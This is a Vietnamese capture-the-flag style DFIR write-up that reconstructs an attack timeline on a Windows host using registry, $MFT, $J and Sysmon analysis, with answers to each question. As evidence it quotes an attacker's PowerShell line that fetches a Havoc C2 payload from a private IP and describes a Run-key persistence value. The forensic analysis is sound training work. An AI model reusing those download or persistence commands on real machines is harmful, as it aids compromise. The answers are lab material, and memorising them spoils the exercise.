# Buổi 4&5 — 0x01 Road to become a DFIR Expert

## 📋 Đề bài

### 1. Scenario
Vào lúc 14:30 chiều thứ Sáu, Bộ phận Hỗ trợ CNTT (IT Helpdesk) của công ty CyberKozy nhận được yêu cầu hỗ trợ khẩn cấp từ một nhân viên thuộc phòng Nhân sự. Nhân viên này báo cáo rằng máy tính làm việc đột nhiên trở nên rất chậm.
Cùng thời điểm đó, đội ngũ Giám sát An ninh mạng (SOC) nhận được các cảnh báo bất thường từ hệ thống SIEM. Máy trạm của nhân viên nói trên đang liên tục thực hiện các truy vấn mạng ra bên ngoài Internet tới một địa chỉ IP lạ không thuộc danh sách phê duyệt của công ty. 
Nhận định đây có thể là một cuộc tấn công mạng, đội ngũ bảo mật đã lập tức cô lập máy của nhân viên này khỏi mạng nội bộ và thực hiện thu thập dữ liệu để phục vụ điều tra. 
* Kịch bản mang tính chất minh họa.

### 2. Role
Bạn là một nhà Điều tra số chân ướt chân ráo mới vào nghề được giao cho một tệp tin chứa dữ liệu thu thập từ máy của nhân viên. Hãy thực hiện tiến hành trích xuất dữ liệu, điều tra để dựng lại timeline hoàn chỉnh của cuộc tấn công.

### 3. Hiện vật được cung cấp

- Link: https://drive.google.com/file/d/1oparz9KRdX1pmKi0doiSBHmM5Qu9P3Dp/view?usp=sharing

### Câu hỏi

1. Xác định computer name của máy bị tấn công?
2. Dựa trên nguồn dữ liệu Users folder và Eventlog, hãy thực hiện phân tích và xác định tên của tệp thực thi độc hại được tải xuống bằng powershell?
3. Xác định C2 framework được kẻ tấn công sử dụng?
4. Việc xác định hex offset của một bản ghi MFT rất hữu ích trong nhiều kịch bản điều tra. Dựa trên phân tích tệp $MFT, hãy xác định chính xác hex offset của entry file đã tìm được ở Q2.
5. Dựa trên phân tích $J, hãy xác định thời gian chính xác mà tệp thực thi độc hại được tạo trên đĩa?
6. Kẻ tấn công sau đó đã sao chép tệp thực thi sang một thư mục khác. Cung cấp đường dẫn đầy đủ của tệp thực thi sau khi được sao chép.
7. Dựa trên nguồn dữ liệu Users folder và Eventlog, hãy xác định địa chỉ IP của kẻ tấn công?
8. Kẻ tấn công đã sử dụng một kỹ thuật để duy trì quyền truy cập (persistence). Dựa trên nguồn dữ liệu Eventlog, hãy xác định MITRE ATT&CK ID của kỹ thuật đó?
9. Tên của giá trị Registry (Registry value) trong phương thức duy trì quyền truy cập của kẻ tấn công là gì?
10. Kẻ tấn công đã thực thi một lệnh để dừng tiến trình, sau đó xóa luôn tệp thực thi ban đầu. Phân tích lệnh này và cho biết thời gian chờ (sleep time) trước khi tệp bị xóa là bao nhiêu milliseconds?
11. Kẻ tấn công đã tải xuống 1 tệp tin khác ngoài tệp thực thi ban đầu. Cung cấp thời gian chính xác tệp đó được tạo trên đĩa thông qua phân tích $J.

---

## 🛠️ Writeup

### Question 1 : Xác định computer name của máy bị tấn công?
Thông thường computer name được lấy từ Registry hive ```System``` vậy nên ta sẽ dùng tool ```Registry Explorer``` để upload nó lên từ ```C\Windows\System32\config```
![image](https://hackmd.io/_uploads/H1WCkSJjzg.png)
Tiếp theo ta sẽ tìm ```ControlSet001\Control\ComputerName\ComputerName``` để tìm ra computer name 
![image](https://hackmd.io/_uploads/H1gLZByjzl.png)
Answer : DESKTOP-LCLOQBD
### Question 2: Dựa trên nguồn dữ liệu Users folder và Eventlog, hãy thực hiện phân tích và xác định tên của tệp thực thi độc hại được tải xuống bằng powershell?
![image](https://hackmd.io/_uploads/S1A2-r1ofl.png)
Dựa vào Users folder ta có thể thầy user là ```revil``` vậy nên ta sẽ tiếp tục đào sâu xem bên trong có gì không
![image](https://hackmd.io/_uploads/Hk2bfrJsMg.png)
Sau một hồi tìm kiếm thì ta thấy được một folder có powershell chứa một file ```ConsoleHost_history.txt``` nằm trong ```C\Users\revil\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline``` 
![image](https://hackmd.io/_uploads/BJtqzBkjGg.png)
Và đây là nội dung của nó
Answer : WatAppSvc.exe
### Question 3 (Câu hỏi nâng cao): Xác định C2 framework được kẻ tấn công sử dụng?
Mình tìm google thử xem và nó ra ![image](https://hackmd.io/_uploads/S1qoVBksfl.png)
Answer : Havoc
### Question 4: Việc xác định hex offset của một bản ghi MFT rất hữu ích trong nhiều kịch bản điều tra. Dựa trên phân tích tệp $MFT, hãy xác định chính xác hex offset của entry file đã tìm được ở Q2.
Giờ ta sẽ Parse file ```$MFT``` bằng MFTECmd 
![image](https://hackmd.io/_uploads/SJIe8Bkozx.png)
Sau đó ta sẽ mở file đó bằng ```Timeline Explorer``` và tìm ```WatAppSvc.exe```
![image](https://hackmd.io/_uploads/SJcgwB1oGx.png)
Nó đã ra được 3 mục  vì vậy ta sẽ tìm thêm và thấy ```WatAppSvc.exe``` ở ```.\Users\revil\Downloads``` là cái đầu tiên và có entry number là 121462 
![image](https://hackmd.io/_uploads/HJXBwrysfg.png)
Công thức tính ```Entry number x 1024 (bytes) = Decimal Values``` 
121462 × 1024 = 124377088
Ta sẽ dùng cyberchef để giải mã 
![image](https://hackmd.io/_uploads/rJ6i_BJiMg.png)
Answer : 769D800
### Question 5: Dựa trên phân tích $J, hãy xác định thời gian chính xác mà tệp thực thi độc hại được tạo trên đĩa?

Định dạng đáp án: YYYY-MM-DD HH:MM:SS

Ex: 2020-01-01 01:01:01
Mình sẽ tiếp tục dùng lệnh ```.\MFTECmd.exe -f '.\$J' --csv .\j_out``` và load nó lên ```Timeline Explorer```
![image](https://hackmd.io/_uploads/HkPwKSJjfg.png)
![image](https://hackmd.io/_uploads/BJt9YSyoMg.png)
Nhìn kĩ hơn ở Update Reasons sẽ có description hành động và thấy khá nhiều FileCreate và chỉ có line đáng nghi nhất là 283882 vì nó được create đầu tiên nên mình sẽ thử solve
Answer : 2026-09-23 07:49:18
### Question 6: Kẻ tấn công sau đó đã sao chép tệp thực thi sang một thư mục khác. Cung cấp đường dẫn đầy đủ của tệp thực thi sau khi được sao chép.

Ex: C:\Users\bear\Desktops\123.exe
Quay trở lại ```$MFT``` sẽ thấy có 3 line thôi và theo timeline thì ban đầu nó ở ```.\Users\revil\Downloads``` sau đó là đến ```.\Users\revil\AppData\Roaming``` ở thời gian tiếp theo nên rất có thể nó được copy sang đây 
![image](https://hackmd.io/_uploads/SJnoqSksGx.png)
Answer : ```C:\Users\revil\AppData\Roaming\WatAppSvc.exe```
### Question 7: Dựa trên nguồn dữ liệu Users folder và Eventlog, hãy xác định địa chỉ IP của kẻ tấn công?
Ex: 100.123.123.123.
Bằng một cách nào đó mình thấy ở ```ConsoleHost_history.txt ``` khi thấy tệp thực thi độc hại thì có  dòng là ```http://192.168.220.129:9090/demon.x64.exe ``` nên mình nghi đây là ip và quả thật ```192.168.220.129``` là nó
Answer : 192.168.220.129
### Question 8: Kẻ tấn công đã sử dụng một kỹ thuật để duy trì quyền truy cập (persistence). Dựa trên nguồn dữ liệu Eventlog, hãy xác định MITRE ATT&CK ID của kỹ thuật đó?
Ex: T1000.001
Ở phần này ta sẽ check logs ở ```C\Windows\System32\winevt\logs``` bằng FTK và thấy ```Microsoft-Windows-Sysmon%4Operational.evtx``` nặng và khá đáng nghi 
![image](https://hackmd.io/_uploads/rkxjhSkoMx.png)
Ta sẽ thử convert riêng nó 
![image](https://hackmd.io/_uploads/BJxkkUJszl.png)
Sau đó sử dụng ```Timeline Explorer``` và filter id ```13``` cùng với ```WatAppSvc.exe``` vì một trong những cách persistence phổ biến là sửa Registry
![image](https://hackmd.io/_uploads/Bk6TQI1iMx.png)
![image](https://hackmd.io/_uploads/By0ogt1ize.png)
Nhìn kĩ các payload thì ta thấy ở record number 29308 là đáng nghi nhất 
![image](https://hackmd.io/_uploads/BkY1-YyjGx.png)
Ta có thể thấy evidence thu thập được là 
Time: ```2026-09-23 08:23:32.249```
Process:``` C:\Windows\system32\reg.exe```
Event: SetValue
Target: ```HKU\\S-1-5-21-3071494587-1417935805-2473863681-1001\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\WatApps```
Value: ```C:\Users\revil\AppData\Roaming\WatAppSvc.exe```
User: ```DESKTOP-LCLOQBD\revil```
Vì trong target có ```SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run``` nên ta sẽ thử dùng Registry Explorer xem ```NTUSER.DAT``` xem có gì không
![image](https://hackmd.io/_uploads/rJ-W4Kyjzg.png)
Mở thư mục y hệt và ta thấy WatApps trong ```C:\Users\revil\AppData\Roaming\WatAppSvc.exe```
Có thể thấy WatApps không phải một file hay một thư mục, mà là một Registry value, và value này chứa đường dẫn tới chương trình cần chạy.
Có thể kết luận đây là kĩ thuật Registry Run Key -> id là T1547.001
![image](https://hackmd.io/_uploads/rkV_SFJoMg.png)
Answer : T1547.001
### Question 9: Tên của giá trị Registry (Registry value) trong phương thức duy trì quyền truy cập của kẻ tấn công là gì? 
Từ payload của record number ```29308``` có thể thấy Registry value là WatApps
Answer : WatApps
### Question 10: Kẻ tấn công đã thực thi một lệnh để dừng tiến trình, sau đó xóa luôn tệp thực thi ban đầu. Phân tích lệnh này và cho biết thời gian chờ (sleep time) trước khi tệp bị xóa là bao nhiêu milliseconds?
Ta sẽ tiếp tục tìm id ```1``` vì nó có ```Process Create``` và description có ```sleep time``` ta sẽ find thêm ```sleep``` để tìm xem 
![image](https://hackmd.io/_uploads/ryK1OKJsGl.png)
Xem kĩ hơn ở payload ![image](https://hackmd.io/_uploads/HyobuYyoGl.png)
Có thể thấy ```Start-Sleep -Seconds 5``` và description yêu cầu thời gian chờ trước khi tệp bị xóa là bao nhiêu milliseconds nên ta tính ra từ 5s sang mili giây là 5000
Answer : 5000
### Question 11: Kẻ tấn công đã tải xuống 1 tệp tin khác ngoài tệp thực thi ban đầu. Cung cấp thời gian chính xác tệp đó được tạo trên đĩa thông qua phân tích $J.
Định dạng đáp án: YYYY-MM-DD HH:MM:SS
Ex: 2020-01-01 01:01:01
Ta đã có tệp ban đầu là ```WatAppSvc.exe``` rồi nên giờ ta sẽ tìm tệp thứ 2 theo như đề bài. Sau một lúc tìm ở file ```Microsoft-Windows-Sysmon%4Operational.evtx``` loay hoay ở id 1 thì tôi nhớ ra đã có ip của kẻ tấn công vì tệp đầu tiên đã lộ cả ip của hắn nên tôi sẽ kết hợp với nó để tìm xem sao 
![image](https://hackmd.io/_uploads/ryCwhFJozg.png)
Nó ra được 2 kết quả thay vì mò cả cái id 1 quá nhiều cái để đọc 
![image](https://hackmd.io/_uploads/Hy1s3FJofe.png)
Tôi sẽ xem cái id ở trên trước vì nó có trước và được format giống hệt với lúc tải ```WatAppSvc.exe``` là ```wr http://192.168.220.129:9090/scvhosts.exe -OutFile scvhosts.exe```
Giờ ta sẽ tiếp tục phân tích ```$J``` và tìm ```scvhosts.exe```
![image](https://hackmd.io/_uploads/SyJvaYyofx.png)
Check kĩ sẽ thấy là entry number đầu tiên được create 
Answer : 2026-09-23 08:03:50
